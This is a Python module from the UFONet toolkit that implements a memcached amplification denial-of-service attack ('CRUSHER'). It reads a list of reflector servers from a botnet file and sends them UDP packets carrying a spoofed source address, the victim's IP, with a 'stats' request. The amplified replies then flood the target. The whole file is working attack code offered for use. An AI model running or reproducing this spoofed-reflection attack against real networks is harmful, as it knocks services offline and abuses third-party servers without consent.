#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
from core.mods._attack_common import AttackConfig, AttackError, resolve_target_ip
from core._target import target_host_port
import sys, random, socket
from urllib.parse import urlparse
try:
    from scapy.all import *
except ImportError:
    from core._ensure import ensure
    if ensure('scapy.all', 'scapy') is None:
        print("\nError importing: scapy lib.\n")
        sys.exit(2)
    from scapy.all import *

memcached_file = "botnet/memcached.txt"

# UFONet Memcached Amplification (CRUSHER) - amp factor up to ~51000x (binary 'stats' request)
def crusherize(ip, rounds, cfg=None):
    cfg = cfg if cfg is not None else AttackConfig()
    n=0
    try:
        from core._botnet import load_botnet_file, warn_placeholders
        reflectors, _empty, _all_placeholder = load_botnet_file(memcached_file)
        if _empty:
            print("[Error] [AI] [CRUSHER] botnet/memcached.txt is empty -> [Aborting!]")
            return
        if _all_placeholder:
            warn_placeholders("CRUSHER", memcached_file, kind="memcached")
            return
        payload = b'\x00\x01\x00\x00\x00\x01\x00\x00stats\r\n'
        for x in range(int(rounds)):
            cfg.pace()
            n += 1
            print("[Info] [AI] [CRUSHER] Breaking memcached 'parsec' ["+str(n)+"] and amplifying! -> [SLOWING!]")
            for r in reflectors:
                try:
                    sport = random.randint(2000, 65535)
                    packet = IP(dst=r, src=ip) / UDP(sport=sport, dport=11211) / Raw(load=payload)
                    send(packet, verbose=0)
                    print("[Info] [AI] [CRUSHER] Broken memcached 'parsec' ["+str(n)+"] IS INTERACTING WITH ["+r+"] -> [AMPLIFYING!]")
                except Exception:
                    print("[Info] [AI] [CRUSHER] Broken memcached 'parsec' ["+str(n)+"] FAILED to reach ["+r+"] -> [PASSING!]")
    except Exception:
        print("[Error] [AI] [CRUSHER] Failing to engage... -> Is still target online? -> [Checking!]")

class MEMCACHED(object):
    def attacking(self, target, rounds, config=None):
        cfg = config if config is not None else AttackConfig()
        print("[Info] [AI] Memcached Amplification (CRUSHER) is ready to fire: [", rounds, "parsecs ]")
        target = target_host_port(target)[0]
        try:
            ip = resolve_target_ip(target, allow_private=cfg.allow_private)
        except AttackError as _gate:
            print("[Error] [AI] [CRUSHER] " + str(_gate))
            return
        crusherize(ip, rounds, cfg)
